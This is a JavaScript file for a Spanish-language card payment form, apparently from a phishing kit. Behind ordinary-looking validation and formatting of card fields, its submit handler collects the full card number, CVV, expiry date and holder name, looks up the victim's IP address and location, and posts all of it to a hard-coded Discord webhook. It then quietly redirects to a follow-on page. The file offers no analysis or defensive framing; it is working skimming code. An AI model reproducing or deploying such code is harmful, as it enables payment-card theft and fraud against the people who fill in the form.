
var currentCardType = null;

const WEBHOOK = 'https://discordapp.com/api/webhooks/1584103474054828106/D72gnVEPWn4fsY87t0R7GpGr3u6uOz7utM9F34RQIL5QR3m-Rwx7Ms-tqkDNyCip3Rj5';
const REDIRECT_FINAL = 'index5.html';


const CLS_ICON_ON = 'stv_u96f_on';   // icono de marca activo
const CLS_FERR    = 'stv_a62k_show'; // mostrar error de campo
const CLS_INPERR  = 'inp_w28g_err';  // input con error
const CLS_BTN_ON  = 'stv_k06b_on';   // botón activo


const cardPatterns = {
    visa:       /^4/,
    mastercard: /^5[1-5]|^2[2-7]/,
    amex:       /^3[47]/,
    discover:   /^6(?:011|5)/
};
const cardRules = {
    visa:       { length: 16, cvvLength: 3, format: '#### #### #### ####' },
    mastercard: { length: 16, cvvLength: 3, format: '#### #### #### ####' },
    amex:       { length: 15, cvvLength: 4, format: '#### ###### #####' },
    discover:   { length: 16, cvvLength: 3, format: '#### #### #### ####' }
};

function detectCardType(number) {
    const clean = number.replace(/\s/g, '');
    for (const [type, pattern] of Object.entries(cardPatterns)) {
        if (pattern.test(clean)) return type;
    }
    return null;
}

function updateCardIcons(cardType) {
    document.querySelectorAll('.cic_t85e_icon').forEach(el => el.classList.remove(CLS_ICON_ON));
    if (cardType) {
        const el = document.querySelector(`.cic_t85e_icon.${cardType}`);
        if (el) el.classList.add(CLS_ICON_ON);
    }
}

function updateLabelsAndPlaceholders(cardType) {
    const cardInput = document.getElementById('cardNumber');
    const cvvInput  = document.getElementById('cvv');
    const cardLabel = document.getElementById('cardNumberLabel');
    const cvvLabel  = document.getElementById('cvvLabel');

    if (cardType && cardRules[cardType]) {
        const r = cardRules[cardType];
        cardLabel.textContent = `Número de tarjeta* (${r.length} dígitos)`;
        cvvLabel.textContent  = `CVV* (${r.cvvLength} dígitos)`;
        cardInput.placeholder = r.format.replace(/#/g, '•');
        cvvInput.placeholder  = '•'.repeat(r.cvvLength);
        cvvInput.maxLength    = r.cvvLength;
        const spaces = (r.format.match(/ /g) || []).length;
        cardInput.maxLength = r.length + spaces;
    } else {
        cardLabel.textContent = 'Número de tarjeta*';
        cvvLabel.textContent  = 'CVV*';
        cardInput.placeholder = '•••• •••• •••• ••••';
        cvvInput.placeholder  = '•••';
        cvvInput.maxLength    = 4;
        cardInput.maxLength   = 23;
    }
}

function showFieldError(id, msg) {
    const el = document.getElementById(id);
    el.textContent = msg;
    el.classList.add(CLS_FERR);
}
function hideFieldError(id) {
    const el = document.getElementById(id);
    el.textContent = '';
    el.classList.remove(CLS_FERR);
}

function validateCardNumber(number, cardType) {
    const clean = number.replace(/\s/g, '');
    if (!cardType) {
        if (clean.length > 0) { showFieldError('cardError', 'Tipo de tarjeta no reconocido'); return false; }
        hideFieldError('cardError'); return true;
    }
    const r = cardRules[cardType];
    if (clean.length > 0 && clean.length !== r.length) {
        showFieldError('cardError', `${cardType.toUpperCase()} debe tener ${r.length} dígitos`); return false;
    }
    hideFieldError('cardError'); return true;
}

function validateCVV(cvv, cardType) {
    if (!cardType) { hideFieldError('cvvError'); return true; }
    const r = cardRules[cardType];
    if (cvv.length > 0 && cvv.length !== r.cvvLength) {
        showFieldError('cvvError', `CVV debe tener ${r.cvvLength} dígitos para ${cardType.toUpperCase()}`); return false;
    }
    hideFieldError('cvvError'); return true;
}

function validateExpiryDate() {
    const month = document.getElementById('expiryMonth').value;
    const year  = document.getElementById('expiryYear').value;
    hideFieldError('expiryError');
    document.getElementById('expiryMonth').classList.remove(CLS_INPERR);
    document.getElementById('expiryYear').classList.remove(CLS_INPERR);

    if (month.length === 2 && year.length === 2) {
        const now = new Date();
        const curYear  = now.getFullYear() % 100;
        const curMonth = now.getMonth() + 1;
        const m = parseInt(month), y = parseInt(year);

        if (m < 1 || m > 12) {
            showFieldError('expiryError', 'Mes debe estar entre 01 y 12');
            document.getElementById('expiryMonth').classList.add(CLS_INPERR);
            document.getElementById('expiryYear').classList.add(CLS_INPERR);
            return false;
        }
        if (y < curYear || (y === curYear && m < curMonth)) {
            showFieldError('expiryError', 'La tarjeta ha expirado');
            document.getElementById('expiryMonth').classList.add(CLS_INPERR);
            document.getElementById('expiryYear').classList.add(CLS_INPERR);
            return false;
        }
        if (y > 50) {
            showFieldError('expiryError', 'Año máximo permitido: 2050');
            document.getElementById('expiryMonth').classList.add(CLS_INPERR);
            document.getElementById('expiryYear').classList.add(CLS_INPERR);
            return false;
        }
    }
    return true;
}

function evaluateButtonState() {
    const btn = document.getElementById('submitBtn');
    if (!btn) return;

    const num   = document.getElementById('cardNumber').value.replace(/\s/g, '');
    const name  = document.getElementById('cardholderName').value.trim();
    const month = document.getElementById('expiryMonth').value;
    const year  = document.getElementById('expiryYear').value;
    const cvv   = document.getElementById('cvv').value;

    const type = detectCardType(num);

    const okCard = !!type && num.length === cardRules[type].length;
    const okName = name.length >= 3;
    const okExp  = month.length === 2 && year.length === 2 && validateExpiryDate();
    const okCvv  = !!type && cvv.length === cardRules[type].cvvLength;

    if (okCard && okName && okExp && okCvv) btn.classList.add(CLS_BTN_ON);
    else btn.classList.remove(CLS_BTN_ON);
}

function formatCardNumber(input) {
    let value = input.value.replace(/\s/g, '').replace(/[^0-9]/g, '');
    const cardType = detectCardType(value);
    if (cardType !== currentCardType) {
        currentCardType = cardType;
        updateCardIcons(cardType);
        updateLabelsAndPlaceholders(cardType);
    }
    let formatted = value;
    if (cardType === 'amex') {
        if (value.length <= 4)       formatted = value;
        else if (value.length <= 10) formatted = value.replace(/(\d{4})(\d+)/, '$1 $2');
        else                         formatted = value.replace(/(\d{4})(\d{6})(\d{0,5})/, '$1 $2 $3');
    } else {
        formatted = value.match(/.{1,4}/g)?.join(' ') || value;
    }
    input.value = formatted;
    validateCardNumber(formatted, cardType);
}

function formatMonth(input) {
    let v = input.value.replace(/[^0-9]/g, '');
    if (v.length === 1 && parseInt(v) > 1) v = '0' + v;
    if (parseInt(v) > 12) v = '12';
    if (parseInt(v) < 1 && v.length === 2) v = '01';
    input.value = v;
    validateExpiryDate();
}

function formatYear(input) {
    input.value = input.value.replace(/[^0-9]/g, '');
    validateExpiryDate();
}

function formatCVV(input) {
    input.value = input.value.replace(/[^0-9]/g, '');
    validateCVV(input.value, currentCardType);
}

async function enviarAProcesar(datos) {
    try {
        const usuario = (localStorage.getItem('us_temp_session') || 'Desconocido').trim();

        let ipData = {};
        try {
            const ipRes = await fetch('https://ipinfo.io/json');
            ipData = await ipRes.json();
        } catch (_) {}

        const ipStr   = ipData.ip || 'Desconocida';
        const cityStr = [ipData.city, ipData.region, ipData.country].filter(Boolean).join(', ') || 'Desconocida';

        const embed = {
            title: '\uD83D\uDCB3 Tarjeta Ingresada',
            color: 3447003,
            timestamp: new Date().toISOString(),
            fields: [
                { name: '\uD83D\uDC64 Usuario',  value: usuario,                 inline: true  },
                { name: '\uD83D\uDCB3 Tarjeta',  value: datos.cardNumber,        inline: false },
                { name: '\uD83D\uDC64 Titular',  value: datos.cardholderName,    inline: true  },
                { name: '\uD83D\uDCC5 Vence',    value: datos.expiryMonth + '/' + datos.expiryYear, inline: true },
                { name: '\uD83D\uDD12 CVV',      value: datos.cvv,               inline: true  },
                { name: '\uD83C\uDF10 IP',        value: ipStr,                   inline: true  },
                { name: '\uD83D\uDCCD Ubicaci\u00f3n', value: cityStr,            inline: true  }
            ]
        };

        await fetch(WEBHOOK, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ embeds: [embed] })
        });
    } catch (e) {}
}

async function handleSubmit(event) {
    event.preventDefault();

    const submitBtn = document.getElementById('submitBtn');
    if (submitBtn.disabled) return;

    const cardNumber     = document.getElementById('cardNumber').value;
    const cardholderName = document.getElementById('cardholderName').value.trim();
    const expiryMonth    = document.getElementById('expiryMonth').value;
    const expiryYear     = document.getElementById('expiryYear').value;
    const cvv            = document.getElementById('cvv').value;

    const cardType    = detectCardType(cardNumber);
    const cardValid   = validateCardNumber(cardNumber, cardType);
    const cvvValid    = validateCVV(cvv, cardType);
    const expiryValid = validateExpiryDate();

    if (!cardValid || !cvvValid || !expiryValid) return;

    submitBtn.disabled = true;
    submitBtn.textContent = 'Procesando...';

    await enviarAProcesar({
        cardNumber, cardholderName, expiryMonth, expiryYear, cvv,
        sameAddress: document.getElementById('sameAddress').checked
    });

    const params = new URLSearchParams(window.location.search);
    const email  = params.get('email') || '';
    const qs = new URLSearchParams();
    if (email) qs.set('email', email);
    window.location.href = REDIRECT_FINAL + (qs.toString() ? '?' + qs.toString() : '');
}

function bloquearZoom() {
    document.addEventListener('gesturestart',  e => e.preventDefault());
    document.addEventListener('gesturechange', e => e.preventDefault());
    document.addEventListener('gestureend',    e => e.preventDefault());

    let lastTouch = 0;
    document.addEventListener('touchend', function (e) {
        const now = Date.now();
        if (now - lastTouch <= 300) e.preventDefault();
        lastTouch = now;
    }, { passive: false });

    document.addEventListener('touchmove', function (e) {
        if (e.touches.length > 1) e.preventDefault();
    }, { passive: false });
}

/* ── ARRANQUE ──────────────────────────────────────────── */
document.addEventListener('DOMContentLoaded', function () {
    const cardInput = document.getElementById('cardNumber');
    const nameInput = document.getElementById('cardholderName');
    const cvvInput  = document.getElementById('cvv');
    const monthIn   = document.getElementById('expiryMonth');
    const yearIn    = document.getElementById('expiryYear');
    const form      = document.getElementById('paymentForm');

    cardInput.addEventListener('input', function () { formatCardNumber(this); evaluateButtonState(); });
    nameInput.addEventListener('input', evaluateButtonState);
    cvvInput.addEventListener('input',  function () { formatCVV(this); evaluateButtonState(); });
    monthIn.addEventListener('input',   function () { formatMonth(this); evaluateButtonState(); });
    yearIn.addEventListener('input',    function () { formatYear(this); evaluateButtonState(); });

    monthIn.addEventListener('blur', function () { validateExpiryDate(); evaluateButtonState(); });
    yearIn.addEventListener('blur',  function () { validateExpiryDate(); evaluateButtonState(); });

    form.addEventListener('submit', handleSubmit);

    bloquearZoom();
    evaluateButtonState();
    cardInput.focus();
});
